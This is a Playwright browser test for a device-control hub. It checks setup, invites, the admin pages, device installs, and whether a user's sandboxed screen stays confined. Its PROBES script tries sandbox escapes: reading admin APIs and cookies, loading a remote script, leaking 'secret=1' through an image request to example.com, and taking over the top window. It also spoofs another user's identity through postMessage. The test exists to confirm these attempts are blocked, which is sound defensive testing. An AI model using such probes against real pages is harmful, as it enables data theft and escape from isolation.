"""Real-browser check: set up a hub, add a person, and prove their screen is held to its sandbox and its grants.

Needs Python and Playwright, so it is not part of `deno task test`. The easy way to run it:
    tests/browser/run.sh chromium
    tests/browser/run.sh webkit        # the engine Safari is built on
That starts a fresh hub, reads the code it prints, and runs this file against it.

By hand, against a hub that nobody has claimed yet:
    BROWSER=chromium python3 tests/browser/screen_sandbox.py http://127.0.0.1:8099 <code> [folder for screenshots]
Set CHROME_PATH to use a Chrome that is already installed. Exits 0 when every check passes.
"""
import asyncio, json, os, re, sys, urllib.request
from playwright.async_api import async_playwright

base, claim = sys.argv[1].rstrip("/"), sys.argv[2]
shots = sys.argv[3] if len(sys.argv) > 3 else None
OWNER_PIN, SAM_PIN = "482915", "739264"
LEVEL = "console/input/1/bus/1/level"
# The drivers that come with the hub: every folder in plugins/ whose plugin.json says it is one. Counted, not
# written down, so that adding a driver to the repository does not break the checks that list devices.
_PLUGINS = os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "plugins")
BUILT_IN = sum(1 for d in os.listdir(_PLUGINS) if os.path.isfile(os.path.join(_PLUGINS, d, "plugin.json")) and json.load(open(os.path.join(_PLUGINS, d, "plugin.json"))).get("kind") == "driver")
results = []

def check(name, ok, detail=""):
    results.append(bool(ok))
    print(("PASS  " if ok else "FAIL  ") + name + (f"\n      {detail}" if detail and not ok else ""))
    return ok

# Run inside the screen: try every way out, report what happened.
PROBES = """
async () => {
  const out = {};
  const attempt = async (name, fn) => { try { await fn(); out[name] = "ALLOWED"; } catch (e) { out[name] = "blocked"; } };
  const socket = (url) => new Promise((ok, no) => { const w = new WebSocket(url); w.onopen = () => { w.close(); ok(); }; w.onerror = () => no(new Error("refused")); });
  const base = document.baseURI.split("/screens/")[0];
  await attempt("read the hub's log over HTTP", () => fetch(base + "/api/log"));
  await attempt("ask the hub who is signed in", () => fetch(base + "/auth/me"));
  await attempt("use the superuser's tools", () => fetch(base + "/admin/api/all"));
  await attempt("open its own connection to the hub", () => socket(base.replace("http", "ws") + "/ws?screen=one-fader"));
  await attempt("reach the internet", () => fetch("https://example.com", { mode: "no-cors" }));
  await attempt("load a script from the internet", () => new Promise((ok, no) => { const s = document.createElement("script"); s.src = "https://example.com/x.js"; s.onload = ok; s.onerror = () => no(new Error()); document.head.append(s); }));
  await attempt("send data out through an image", () => new Promise((ok, no) => { const i = new Image(); i.onload = ok; i.onerror = () => no(new Error()); i.src = "https://example.com/leak.png?secret=1"; }));
  await attempt("read the page around it", () => parent.document.title);
  await attempt("read the hub page's storage", () => localStorage.getItem("x"));
  await attempt("read the session cookie", () => { if (!document.cookie) throw new Error("nothing"); });
  await attempt("open a popup", () => { const w = window.open("https://example.com"); if (!w) throw new Error(); w.close(); });
  await attempt("send the whole page somewhere else", () => { top.location.href = "https://example.com"; });
  out.origin = self.origin;
  return out;
}
"""

ASK = """([plugin, key, value]) => new Promise((res) => {
  const ref = "probe-" + Math.random();
  addEventListener("message", (e) => { if (e.data.type === "ack" && e.data.ref === ref) res(e.data); });
  parent.postMessage({ type: "set", plugin, key, value, ref }, "*");
  setTimeout(() => res({ timeout: true }), 1500);
})"""

async def choose(frame, canvas_id):
    """Open the list of canvases and choose one, as a person would."""
    await frame.locator("#switchName").click()
    await frame.locator(f'#switchList [data-id="{canvas_id}"]').click()

def qr_read(png):
    # Read a picture of a code with a reader this project did not write. None where that reader is not installed.
    try:
        import cv2, numpy as np
    except Exception:
        return None
    img = cv2.imdecode(np.frombuffer(png, np.uint8), cv2.IMREAD_GRAYSCALE)
    readers = [cv2.QRCodeDetector()] + ([cv2.QRCodeDetectorAruco()] if hasattr(cv2, "QRCodeDetectorAruco") else [])
    for k in (1, 2, 3, 0.5):
        big = cv2.resize(img, None, fx=k, fy=k, interpolation=cv2.INTER_NEAREST)
        big = cv2.copyMakeBorder(big, 40, 40, 40, 40, cv2.BORDER_CONSTANT, value=int(img[img.shape[0] // 2, 3]))
        for reader in readers:
            val = reader.detectAndDecode(big)[0]
            if val: return val
    return ""

async def qr_shown(page, link, into, save=None):
    # Draw the code for a link as the invite dialog would, and say whether it is dark on light and reads back.
    await page.evaluate("([link, into]) => { const p = qrPicture(link, 'QR code for the invite link'); p.id = 'qrTry'; document.querySelector(into).append(p); }", [link, into])
    light = lambda rgb: sum(int(n) for n in rgb[rgb.index("(") + 1:rgb.index(")")].split(",")[:3])
    ground = await page.locator("#qrTry").evaluate("(e) => getComputedStyle(e).backgroundColor")
    ink = await page.locator("#qrTry path").evaluate("(e) => getComputedStyle(e).fill")
    wide = await page.locator("#qrTry").evaluate("(e) => e.getBoundingClientRect().width")
    read = qr_read(await page.locator("#qrTry").screenshot())
    if save: await page.screenshot(path=save)
    await page.evaluate("() => document.getElementById('qrTry').remove()")
    if read is not None and read != link: print("   read back:", repr(read))
    return light(ink) + 300 < light(ground) and wide >= 150 and (read is None or read == link)

async def main():
    async with async_playwright() as p:
        engine = os.environ.get("BROWSER", "chromium")
        opts = {"args": ["--no-sandbox"]} if engine == "chromium" else {}
        if engine == "chromium" and os.environ.get("CHROME_PATH"): opts["executable_path"] = os.environ["CHROME_PATH"]
        b = await getattr(p, engine).launch(**opts)
        print(f"browser: {engine} {b.version}")
        # One device pixel to a CSS pixel. A sandboxed screen is drawn by a separate process, and Chromium does
        # not always carry a pretended pixel density into it: after a screenshot, a click meant for a screen
        # could land at half its coordinates. With nothing to carry, there is nothing to get out of step.
        phone = dict(viewport={"width": 390, "height": 844}, has_touch=True, is_mobile=True, device_scale_factor=1)
        errors = []

        # --- The owner sets up the hub ---
        owner_ctx = await b.new_context(**phone)
        owner = await owner_ctx.new_page()
        owner.on("pageerror", lambda e: errors.append(str(e)))
        await owner.goto(base + "/")
        check("a new hub sends everyone to setup", owner.url.endswith("/setup"), owner.url)
        await owner.fill("#code", claim); await owner.fill("#name", "Evan")
        await owner.fill("#secret", OWNER_PIN); await owner.fill("#again", OWNER_PIN)
        if shots: await owner.screenshot(path=f"{shots}/1-setup.png")
        await owner.click("#go"); await owner.wait_for_url("**/admin")
        check("claiming it signs the owner in and lands them where setting up happens", True)
        await owner.wait_for_selector("#setup:not([hidden]) .step")
        todo = await owner.locator("#setup .step:not(.done)").all_inner_texts()
        check("a new owner is shown what is left to do, in order", [t.split("\n")[0] for t in todo] == ["Connect a screen to a device", "Invite your team"], str(todo))
        if shots: await owner.screenshot(path=f"{shots}/1b-first-look.png")

        # --- The admin is six places, each at its own address ---
        async def more(row):
            # A person's less common actions are under More. Open it, so its buttons can be pressed and seen.
            menu = row.locator("details.more")
            if await menu.count() and not await menu.evaluate("(d) => d.open"):
                await menu.locator("summary").click()
        async def place(name):
            await owner.locator("#places a", has_text=name).click()
        async def places_shown():
            return await owner.evaluate("() => [...document.querySelectorAll('.place')].filter((p) => !p.hidden).map((p) => p.dataset.place)")
        # A change that hands out power is confirmed once, and that holds for a few minutes.
        async def confirm():
            if await owner.locator("#confirm").count(): await owner.fill("#confirm", OWNER_PIN)
        # Something done from a page: done at once while unlocked, and otherwise asked about once in the dialog.
        async def act():
            await owner.wait_for_timeout(250)
            if await owner.locator("#dlg[open]").count():
                await confirm(); await owner.click("#dlgOk"); await owner.wait_for_selector("#dlg:not([open])", state="attached")
        check("there are six places", await owner.locator("#places a").all_inner_texts() == ["Home", "Devices", "Screens", "Automations", "People", "Settings"])
        # Pulled past its top, a page with the bar does not stretch: the bar and the list of places cannot come apart.
        check("the admin pages do not stretch when pulled", await owner.evaluate("() => getComputedStyle(document.documentElement).overscrollBehaviorY") == "none")
        # The hub's colors are written down once and every page reads them by name.
        accent = "() => getComputedStyle(document.documentElement).getPropertyValue('--accent').trim()"
        hub_accent = await owner.evaluate(accent)
        # The page is the color named for the page behind everything, whatever value that name has.
        chassis = "() => { const t = document.createElement('i'); t.style.color = 'var(--chassis)'; document.body.append(t); const c = getComputedStyle(t).color; t.remove(); return c; }"
        check("the admin pages have the hub's colors", hub_accent.startswith("#") and await owner.evaluate("() => getComputedStyle(document.body).backgroundColor") == await owner.evaluate(chassis), hub_accent)
        check("a new owner starts at Home, which says how the hub is", await places_shown() == [""] and "All systems normal" in await owner.locator("#homeStatus").inner_text(), await owner.locator("#home").inner_text())
        check("Home lists each device and how it is", await owner.locator("#homeDeviceList a.line").count() == BUILT_IN and "Connected" in await owner.locator("#homeDeviceList").inner_text(), await owner.locator("#homeDeviceList").inner_text())
        check("with nothing waiting, nothing claims to need you", not await owner.locator("#needs").is_visible())
        await place("Devices")
        check("choosing a place changes the address and shows only that place", owner.url.endswith("/admin/devices") and await places_shown() == ["devices"] and await owner.title() == "Devices | Skillfully", owner.url)
        await owner.locator("#drivers h3 a", has_text="Simulated switch").click()
        check("each device has a page of its own, at its own address", owner.url.endswith("/admin/devices/sim-switch") and await owner.locator("#deviceTop h2").inner_text() == "Simulated switch" and not await owner.locator("#devicesIntro").is_visible(), owner.url)
        page = await owner.locator("#drivers").inner_text()
        check("the page holds everything about the device, in the order the work happens", [page.index(t) for t in ["Settings", "Network access", "Values and actions", "Control", "Used by", "About"]] == sorted(page.index(t) for t in ["Settings", "Network access", "Values and actions", "Control", "Used by", "About"]), page)
        await owner.reload(); await owner.wait_for_selector("#deviceTop h2")
        check("which survives loading the page again", await places_shown() == ["devices"] and await owner.locator("#deviceTop h2").inner_text() == "Simulated switch")
        await owner.go_back(); await owner.wait_for_function("(n) => document.querySelectorAll('#drivers .item').length === n", arg=BUILT_IN)
        check("and the back button goes back", owner.url.endswith("/admin/devices"), owner.url)
        await owner.goto(base + "/admin/devices/no-such-thing"); await owner.wait_for_selector("#drivers .item")
        check("an address for a device that is not there says so and shows the ones that are", await owner.locator("#oneDeviceGone").is_visible() and await owner.locator("#drivers .item").count() == BUILT_IN)
        # --- What is decided about each device is also a text file, and the Hub place says what the files hold ---
        await place("Settings"); await owner.wait_for_selector("#secConfig:not([hidden]) #configList p")
        told = await owner.locator("#secConfig").inner_text()
        check("the Hub place says where each device's decisions are kept as text", "/config/devices" in told and "Secrets are never written" in told, told)
        check("and that the files say what the hub says, when nobody has edited one", "In sync. No pending changes." in told, told)
        await owner.goto(base + "/admin/people"); await owner.wait_for_selector("#people .item")
        check("an address can be opened directly", await places_shown() == ["people"])
        if shots: await owner.screenshot(path=f"{shots}/1c-people-place.png")
        # On a phone the places are along the bottom, under a thumb. On a wide screen they are down the side.
        size = owner.viewport_size
        bar = await owner.locator("#places").bounding_box()
        check("on a phone the places run along the bottom", bar["width"] > bar["height"] and bar["y"] + bar["height"] >= size["height"] - 1, str(bar))
        await owner.set_viewport_size({"width": 1280, "height": 800})
        bar = await owner.locator("#places").bounding_box(); card = await owner.locator("#secPeople").bounding_box()
        check("on a wide screen they run down the side, clear of the page", bar["height"] > bar["width"] and bar["x"] == 0 and card["x"] >= bar["width"], f"{bar} {card}")
        if shots: await owner.screenshot(path=f"{shots}/1d-wide.png")
        await owner.set_viewport_size(size)

        async def admin(path, body):
            r = await owner_ctx.request.post(base + path, data=json.dumps(body), headers={"content-type": "application/json"})
            return await r.json()
        async def state(plugin):
            return await (await owner_ctx.request.get(f"{base}/api/state?plugin={plugin}")).json()

        # --- The owner adds Sam, through the People page ---
        await owner.goto(base + "/admin/screens")
        # --- A screen reaches nothing until the owner gives it a connection ---
        async def give(screen, *devices):
            item = owner.locator("#screens .item", has=owner.locator("h3", has_text=screen))
            await item.get_by_role("button", name="Choose devices").click()
            for d in devices:
                await owner.locator("#dlgBody label.check", has_text=d).locator("input").check()
            await confirm(); await owner.click("#dlgOk"); await owner.wait_for_selector("#dlg:not([open])", state="attached")
            return item
        await owner.wait_for_selector("#screens .item")
        fader_item = owner.locator("#screens .item", has=owner.locator("h3", has_text="One fader"))
        check("a new hub has given no screen any connection", "No devices" in await fader_item.inner_text(), await fader_item.inner_text())
        await give("One fader", "Simulated board")
        await owner.wait_for_selector("#screens .chip.on:has-text('Simulated board')")
        check("the owner gives One fader the soundboard, with their own PIN", True)
        check("having confirmed once, the page says for how long that holds", await owner.locator("#lockbar").is_visible() and "Unlocked: 5 minutes left" in await owner.locator("#lockbar").inner_text(), await owner.locator("#lockbar").inner_text())

        await place("People")
        await owner.fill("#newName", "Sam"); await owner.click("#add button")
        await owner.get_by_text("Add suggested role: Musician").click()
        await owner.wait_for_selector("#roles h3:has-text('Musician')")
        check("a screen's suggested role can be added in one tap", True)
        sam = owner.locator(".item", has=owner.locator("h3", has_text="Sam"))
        await sam.get_by_role("button", name="Roles").click()
        await owner.locator("#dlgBody label.check", has_text="Musician").locator("input").check()
        check("and the next change is not asked to be confirmed again", await owner.locator("#confirm").count() == 0)
        await confirm(); await owner.click("#dlgOk"); await owner.wait_for_selector("#dlg:not([open])", state="attached")
        await sam.get_by_role("button", name="Assign").click()
        check("the People page asks for what the screen's abilities need per person", await owner.locator("#slot_ears").count() == 1)
        await owner.fill("#slot_ears", "1"); await owner.click("#dlgOk"); await owner.wait_for_selector("#dlg:not([open])", state="attached")
        await sam.get_by_role("button", name="Invite").click()
        invite = (await owner.locator("#dlgBody .code").inner_text()).strip()
        # A QR code opens the invite on a phone. This hub is at an address only this computer can open, so none is offered.
        check("no QR code is offered for an address no phone can open, and the page says why", await owner.locator("#dlgBody .qr").count() == 0 and "phones cannot open" in await owner.locator("#noQr").inner_text())
        check("the code is drawn by the page itself, for an address a phone can open", await qr_shown(owner, "http://192.168.1.20:8080/join#" + invite, "#dlgBody", f"{shots}/2b-invite-qr.png" if shots else None))
        await owner.click("#dlgOk"); await owner.wait_for_selector("#dlg:not([open])", state="attached")
        check("an invitation is shown for Sam", len(invite) == 9, invite)
        if shots: await owner.screenshot(path=f"{shots}/2-people.png", full_page=True)

        # --- Sam joins on another phone ---
        sam_ctx = await b.new_context(**phone)
        pg = await sam_ctx.new_page()
        pg.on("pageerror", lambda e: errors.append(str(e)))
        await pg.goto(base + "/")
        check("someone who is not signed in is sent to sign in", pg.url.endswith("/signin"), pg.url)
        # The sign-in page has finished asking the hub what it needs before anything else is typed in the bar.
        await pg.wait_for_selector("#name")
        await pg.goto(f"{base}/join#{invite}")
        await pg.fill("#secret", SAM_PIN); await pg.fill("#again", SAM_PIN); await pg.click("#go")
        await pg.wait_for_url("**/s/one-fader"); await pg.wait_for_timeout(900)
        check("joining lands Sam on the musician's home screen", True)
        fr = next((f for f in pg.frames if "/screens/one-fader/" in f.url), None)
        if not check("the screen is framed", fr is not None): await b.close(); return
        check("the screen is linked to the hub through the shell", await fr.inner_text("#linkText") == "Connected")

        # The screen says "ready" once. Whichever of the frame's script and the screen's page arrives first, the
        # screen must end up connected. Here the frame's script is held back, and then the screen's page is.
        async def linked_when_late(what, pattern):
            late = await sam_ctx.new_page()
            async def hold(route):
                await asyncio.sleep(1.5)
                await route.continue_()
            await late.route(pattern, hold)
            await late.goto(f"{base}/s/one-fader")
            ok = True
            try:
                await late.frame_locator("#screen").locator("#linkText", has_text="Connected").wait_for(timeout=8000)
            except Exception:
                ok = False
            check(f"the screen connects when {what} arrives late", ok)
            await late.close()
        await linked_when_late("the frame's own script", "**/_hub/shell.js")
        await linked_when_late("the screen's page", "**/screens/one-fader/index.html")
        check("it knows which ear mix is Sam's", "bus 1" in await fr.inner_text("#inputName"), await fr.inner_text("#inputName"))
        await pg.locator("#barWho", has_text="S").wait_for()
        check("the bar shows who is signed in, as initials", await pg.inner_text("#barWho") == "S" and await pg.get_attribute("#barWho", "aria-label") == "Account: Sam")
        tabs = await pg.locator("#barList a").all_text_contents()
        await pg.click("#barWho"); menu = await pg.locator("#barMenu").inner_text(); await pg.click("#barWho")
        check("Sam's screens are the ear mix alone; the account menu has the account and no admin", tabs == ["One fader"] and "Account" in menu and "Sign out" in menu and "Admin" not in menu and await pg.locator("#barAdmin").is_hidden(), f"{tabs} {menu}")

        # Drag the fader. Pointer moves from a mouse reach the page the same way a finger's do, in every engine.
        box = await (await fr.query_selector("#fader")).bounding_box()
        y = box["y"] + box["height"] / 2
        xs = [box["x"] + box["width"] * (0.05 + 0.01 * k) for k in range(70)]
        before = (await state("sim-console"))[LEVEL]
        await pg.mouse.move(xs[0], y); await pg.mouse.down()
        for x in xs[1:]:
            await pg.mouse.move(x, y); await pg.wait_for_timeout(12)
        await pg.mouse.up()
        # What the screen believes the finger chose. A screen's frame can run in its own process, so the last
        # moves may land a moment after the call above returns: give them that moment. The screen ignores the
        # hub's answers for longer than this after a move, so what is read here is still the finger's choice.
        await pg.wait_for_timeout(150)
        chosen = float(await fr.get_attribute("#fader", "aria-valuenow"))
        await pg.wait_for_timeout(900)
        held = (await state("sim-console"))[LEVEL]
        shown = (await fr.inner_text("#db")).replace("\n", "").replace("dB", "")
        # Engines deliver the last few pointer moves of a fast drag differently, so where the drag ends is
        # allowed a little room. What must hold everywhere: the value the screen settled on is the one the
        # board ends up holding. A lost last move, or an old value snapping back, fails here.
        check("a drag moves the fader to about where the finger stopped", chosen != before and abs(chosen - -10) <= 1.5, f"started at {before}, the screen chose {chosen}")
        check("the board ends up holding what the screen chose", held == chosen, f"the screen chose {chosen}, the board holds {held}")
        check("the screen shows what the board holds", float(shown) == held, shown)
        log_text = await fr.inner_text("#log")
        check("the screen's history is filled through the bridge, as Sam's own", "You set the level" in log_text, log_text[:80])
        for _ in range(30):
            if "You moved the level from" in await fr.inner_text("#log"): break
            await pg.wait_for_timeout(100)
        log_text = await fr.inner_text("#log")
        check("a drag is in the history as its first step and where it came to rest, not as every position", "You moved the level from Off to" in log_text and log_text.count("You set the level") == 1, log_text[:300])
        if shots: await pg.screenshot(path=f"{shots}/3-sam.png", full_page=True)

        # --- Now behave badly from inside the screen ---
        got = await fr.evaluate(PROBES)
        check("the screen has no origin of its own", got.pop("origin") == "null")
        for name, outcome in got.items():
            check(f"the screen cannot {name}", outcome == "blocked", outcome)
        await fr.evaluate("""() => { const f = document.createElement("form"); f.action = "https://example.com"; f.method = "post"; document.body.append(f); f.submit(); }""")
        await pg.wait_for_timeout(600)
        check("the screen cannot submit a form to the internet", "/screens/one-fader/" in fr.url and pg.url.endswith("/s/one-fader"), f"{fr.url} | {pg.url}")

        # Ask the hub, through the bridge, for things Sam was not granted.
        ack = await fr.evaluate(ASK, ["sim-switch", "switch/outlet/1/on", True])
        check("Sam's screen cannot flip a switch", ack.get("ok") is False and ack.get("error", {}).get("code") == "not_allowed", json.dumps(ack))
        ack = await fr.evaluate(ASK, ["sim-console", "console/input/1/bus/2/level", 10])
        check("Sam's screen cannot touch someone else's ear mix", ack.get("ok") is False and ack.get("error", {}).get("code") == "not_allowed", json.dumps(ack))
        check("the switch did not move", (await state("sim-switch"))["switch/outlet/1/on"] is False)
        check("the other ear mix did not move", (await state("sim-console"))["console/input/1/bus/2/level"] == -90)
        log = await (await owner_ctx.request.get(base + "/api/log?type=skillfully.command.rejected")).json()
        check("both attempts are in the log under Sam's ID", len(log) == 2 and all(e["via"] == "screen/one-fader" and e["actor"].startswith("p_") for e in log), json.dumps(log)[:200])
        check("a screen cannot say it is someone else", await fr.evaluate("""() => new Promise((res) => {
            addEventListener("message", (e) => { if (e.data.type === "hello") res(false); });
            parent.postMessage({ type: "hello", actor: "p_someoneelse" }, "*");
            setTimeout(() => res(true), 500);
        })"""))

        # --- The owner turns Sam off: the phone is cut off at once ---
        people = (await (await owner_ctx.request.get(base + "/admin/api/all")).json())["people"]
        sam_id = next(x["id"] for x in people if x["name"] == "Sam")
        await admin("/admin/api/person/disabled", {"id": sam_id, "disabled": True})
        await pg.wait_for_url("**/signin", timeout=5000)
        check("turning a person off signs their phone out within seconds", True)
        # WebKit reports a refused attempt to leave the sandbox as a page error. That is the sandbox working.
        unexpected = [e for e in errors if "allow-top-navigation" not in e]
        # --- A screen nobody wrote for a device: Controls, given only the switch ---
        await owner.goto(base + "/admin/screens"); await owner.wait_for_selector("#screens .item")
        await give("Controls", "Simulated switch")
        await owner.goto(base + "/s/controls"); await owner.wait_for_timeout(1200)
        cf = next((f for f in owner.frames if "/screens/controls/" in f.url), None)
        if check("Controls is framed like any other screen", cf is not None):
            cards = await cf.locator(".card h2").all_text_contents()
            check("it shows the switch it was given, and not the soundboard it was not", cards == ["Simulated switch"], str(cards))
            outlet = cf.locator(".row", has_text="switch/outlet/2/on")
            await outlet.get_by_role("button").click(); await owner.wait_for_timeout(700)
            check("pressing a value it was never written for changes the device", (await state("sim-switch"))["switch/outlet/2/on"] is True)
            check("and the screen shows what the device now holds", await outlet.get_by_role("button").inner_text() == "On")
            if shots: await owner.screenshot(path=f"{shots}/4-controls.png", full_page=True)

        # --- Adding a device nobody wrote a driver for, from the store, without leaving the admin page ---
        lamp_port = os.environ.get("LAMP_PORT", "7007")
        await owner.goto(base + "/admin/devices"); await owner.wait_for_selector("#addDevice:not([hidden])")
        await owner.click("#addDevice")
        check("Add a device opens the catalog, at an address of its own", owner.url.endswith("/admin/devices/add") and await places_shown() == ["devices/add"], owner.url)
        await owner.wait_for_selector("#catCompanion:not([hidden]) #catList .maker")
        # Opened straight at that address (a bookmark, or the page loaded again), it is the same catalog.
        await owner.goto(base + "/admin/devices/add")
        await owner.wait_for_selector("#catCompanion:not([hidden]) #catList .maker")
        check("the catalog can be opened at its own address, not only by pressing the button", await places_shown() == ["devices/add"])
        told = await owner.locator("#catalog").inner_text()
        check("Bitfocus Companion modules are a section of their own, with credit and what running one means", "Bitfocus Companion modules" in told and "published by Bitfocus" in told and "need your approval for network access" in told, told)
        check("the hub knows who signed the store's list, so the page does not warn about it", await owner.locator("#catNote").get_attribute("data-unsigned") == "" and "not signed" not in told, told)
        check("with nothing typed, the section lists makers and how many modules each has", "1 module" in await owner.locator("#catList .maker").first.inner_text(), await owner.locator("#catList").inner_text())
        await owner.locator("#catList .maker").first.click(); await owner.wait_for_selector("#catList .catItem")
        shelf = await owner.locator("#catList").inner_text()
        check("a maker opens to its modules, each saying what it is and how far it has been proven", "Test lamp" in shelf and "Tested in simulation" in shelf and "All makers" in shelf, shelf)
        await owner.fill("#catFind", "no such thing anywhere"); await owner.wait_for_function("() => document.querySelector('#catNote').textContent.includes('No matches. You can still install')")
        check("typing something the store does not have says so, and that a file still works", "install a module from a file" in await owner.locator("#catNote").inner_text())
        await owner.fill("#catFind", "pretend LAMP"); await owner.wait_for_selector("#catList .catItem")
        check("typing finds a module by what it does, whatever the capitals", "Test lamp" in await owner.locator("#catList").inner_text())
        if shots: await owner.screenshot(path=f"{shots}/5a-catalog.png", full_page=True)
        await owner.locator("#catList .catItem", has_text="Test lamp").get_by_role("button", name="Install").click()
        await owner.wait_for_selector("#pkgRest:not([hidden])")
        told = await owner.locator("#pkgRest").inner_text()
        check("choosing shows what it is, its license, and where it was built from", "skillfully-test-lamp 1.0.0" in told and "MIT license" in told and "source code" in told, told)
        check("and what the store lets it do without asking", "Allowed by the store without asking" in told and "requires your approval" in told)
        await owner.fill("#devName", "Stage lamp")
        await owner.locator("#pkgRest label.check", has_text="Controls").locator("input").check()
        await confirm()
        if shots: await owner.screenshot(path=f"{shots}/5-add-device.png", full_page=True)
        await owner.click("#dlgOk")
        # Its settings open by themselves, drawn from what the module says it takes.
        await owner.wait_for_selector("#set_host", timeout=15000)
        check("adding ends at the new device's own address", "/admin/devices/companion-skillfully-test-lamp" in owner.url, owner.url)
        check("its settings are on its page, with the module's own labels", "Lamp address" in await owner.locator("#deviceSettings").inner_text() and not await owner.locator("#dlg[open]").count())
        check("and its own defaults", await owner.input_value("#set_port") == "7000")
        await owner.fill("#set_host", "127.0.0.1"); await owner.fill("#set_port", lamp_port)
        if shots: await owner.screenshot(path=f"{shots}/6-settings.png", full_page=True)
        # The hub asks how things are every few seconds. What is being typed is not drawn over when it does.
        await owner.wait_for_timeout(4500)
        check("what is typed into a device's page stays there while the page keeps itself current", await owner.input_value("#set_host") == "127.0.0.1")
        await owner.locator("#deviceSettings").get_by_role("button", name="Save").click()
        lamp_item = owner.locator("#drivers")
        # The store answered for the address it was given, so it connects and nobody is asked anything.
        await lamp_item.locator("#deviceStatus.ok").wait_for(timeout=15000)
        card = await lamp_item.inner_text()
        check("the page says in plain words that it is connected", "Connected" in card, card)
        check("and where it came from, under what license", "from the store" in card and "MIT license" in card and "Source code" in card, card)
        check("it arrives watched only, and the page says what that means", "Read-only. The hub monitors this device and sends it nothing." in card, card)
        check("and says which screen uses it", "Controls · In use" in await owner.locator("#deviceScreens").inner_text(), card)
        # Try it: the device is seen working before anyone is let near it.
        rows = (await (await owner_ctx.request.get(base + "/admin/api/driver/try?id=companion-skillfully-test-lamp")).json())
        turn_on = next(a["label"] for a in rows["actions"] if a["key"] == "generic/action/on")
        power = next(r["label"] for r in rows["readings"] if r["key"] == "generic/reading/power")
        await owner.wait_for_selector("#tryList .reading")
        tried = await owner.locator("#deviceTry").inner_text()
        check("while it is only watched, its page shows what it reports", power in tried and "Actions are disabled while the device is read-only" in tried, tried)
        check("and its buttons are there, and do nothing yet", await owner.locator("#tryList .action", has_text=turn_on).first.get_by_role("button", name="Run").is_disabled())
        await lamp_item.get_by_role("button", name="Enable control").click(); await act()
        await owner.locator("#deviceControl", has_text="Control enabled. Screens that use this device can change it.").wait_for(timeout=10000)
        check("letting people control it is one tap on its page", True)
        check("a long value a device reports does not make its page wider than the phone", await owner.evaluate("() => document.documentElement.scrollWidth <= innerWidth"), str(await owner.evaluate("() => [document.documentElement.scrollWidth, innerWidth]")))
        do_it = owner.locator("#tryList .action", has_text=turn_on).first.get_by_role("button", name="Run")
        await owner.wait_for_function("() => [...document.querySelectorAll('#tryList .action button')].some((b) => !b.disabled)", timeout=10000)
        await do_it.click(); await act()
        await owner.locator("#tryList .reading", has_text=power).locator("b", has_text="on").wait_for(timeout=15000)
        check("then a button on its page really does it, and the reading beside it moves", True)
        # An action that needs something typed in is done from the device's own page, with no screen.
        level_row = owner.locator("#tryList .action", has_text="Set level").first
        check("an action that asks for something first says so, and can be pressed", "Requires input" in await level_row.inner_text() and await level_row.get_by_role("button", name="Run").is_enabled(), await level_row.inner_text())
        await level_row.get_by_role("button", name="Run").click()
        await owner.locator("#dlg[open] #opt-level").wait_for()
        check("it asks on the page for what the action needs, with the module's note beside it", "Full is 100." in await owner.locator("#dlgBody").inner_text())
        await owner.fill("#opt-level", "30")
        if await owner.locator("#dlg #confirm").count(): await owner.fill("#dlg #confirm", OWNER_PIN)
        await owner.click("#dlgOk")
        await owner.locator("#tryList .reading", has_text="Level").locator("b", has_text="30").wait_for(timeout=15000)
        check("and what was typed reaches the device", True)
        tried = await owner.locator("#tryList").inner_text()
        check("what the module's author put together comes first, under the author's headings", 0 <= tried.find("Levels") < tried.find("Full brightness") < tried.find("Power") < tried.find("Lamp on") < tried.find("Other") < tried.find(turn_on), tried)
        check("and a press that is not one plain action is not offered", "Two things at once" not in tried and "not there" not in tried)
        await owner.locator("#tryList .ready", has_text="Full brightness").get_by_role("button", name="Run").click(); await act()
        await owner.locator("#tryList .reading", has_text="Level").locator("b", has_text="100").wait_for(timeout=15000)
        check("a ready-made button does its action with the options its author chose", True)
        if shots: await owner.screenshot(path=f"{shots}/7a-try-it.png", full_page=True)
        if shots: await lamp_item.scroll_into_view_if_needed(); await owner.screenshot(path=f"{shots}/7-device.png")

        # --- The store publishes a newer version. The hub notices, and updating keeps what was decided ---
        check("a device at the store's version is not offered an update", await lamp_item.get_by_role("button", name="Update to 1.1.0").count() == 0)
        # Straight to this computer, whatever proxy the machine running the test is set up with.
        urllib.request.build_opener(urllib.request.ProxyHandler({})).open(f"http://127.0.0.1:{os.environ.get('STORE_PORT', '7008')}/publish-newer").read()
        await lamp_item.locator(".update").wait_for(timeout=20000)
        check("the page says the store has a newer version", "Update available: version 1.1.0" in await lamp_item.inner_text(), await lamp_item.inner_text())
        await lamp_item.get_by_role("button", name="Update to 1.1.0").click()
        told = await owner.locator("#dlgBody").inner_text()
        check("updating says what stays and what happens", "Name, settings and network permissions are kept" in told and "Tested with hardware" in told and "restarts briefly" in told, told)
        await confirm()
        if shots: await owner.screenshot(path=f"{shots}/7b-update.png", full_page=True)
        await owner.click("#dlgOk"); await owner.wait_for_selector("#dlg:not([open])", state="attached")
        await lamp_item.locator(".update").wait_for(state="detached", timeout=20000)
        await lamp_item.locator("#deviceStatus.ok").wait_for(timeout=20000)
        card = await lamp_item.inner_text()
        check("after updating it is the new version, connected, still controlled, still on its screen", "1.1.0" in card and "Connected" in card and "Control enabled. Screens" in card and "Controls · In use" in card, card)

        # --- The same module from a file, which nobody has answered for: it has to ask ---
        await owner.locator("#oneDevice a").click(); await owner.wait_for_selector("#addDevice:not([hidden])")
        check("a device's page leads back to the list, where adding is", owner.url.endswith("/admin/devices") and await owner.locator("#drivers .item").count() == BUILT_IN + 1, owner.url)
        await owner.click("#addDevice"); await owner.click("#catFile")
        check("nothing can be added before a file is chosen", await owner.locator("#dlgOk").is_disabled())
        await owner.set_input_files("#pkg", os.path.join(os.path.dirname(__file__), "..", "fixtures", "companion", "skillfully-test-lamp-1.0.0.tgz"))
        await owner.wait_for_selector("#pkgRest:not([hidden])")
        facts = await owner.locator("#pkgRest .facts").inner_text()
        check("from a file, it starts with no access to the network", "No network access until you approve" in facts and "Not reviewed" in facts, facts)
        await owner.fill("#devName", "Spare lamp"); await confirm(); await owner.click("#dlgOk")
        await owner.wait_for_selector("#set_host", timeout=15000)
        await owner.fill("#set_host", "127.0.0.1"); await owner.fill("#set_port", lamp_port)
        await owner.locator("#deviceSettings").get_by_role("button", name="Save").click()
        spare = owner.locator("#drivers")
        await spare.locator("#deviceStatus.wait").wait_for(timeout=15000)
        check("a device that needs something says it is waiting for you", "Waiting for permission" in await spare.inner_text(), await spare.inner_text())
        check("and holds nothing until you answer", await owner.locator("#deviceReach .grant").count() == 0)
        # Home is where something waiting on the superuser is seen first.
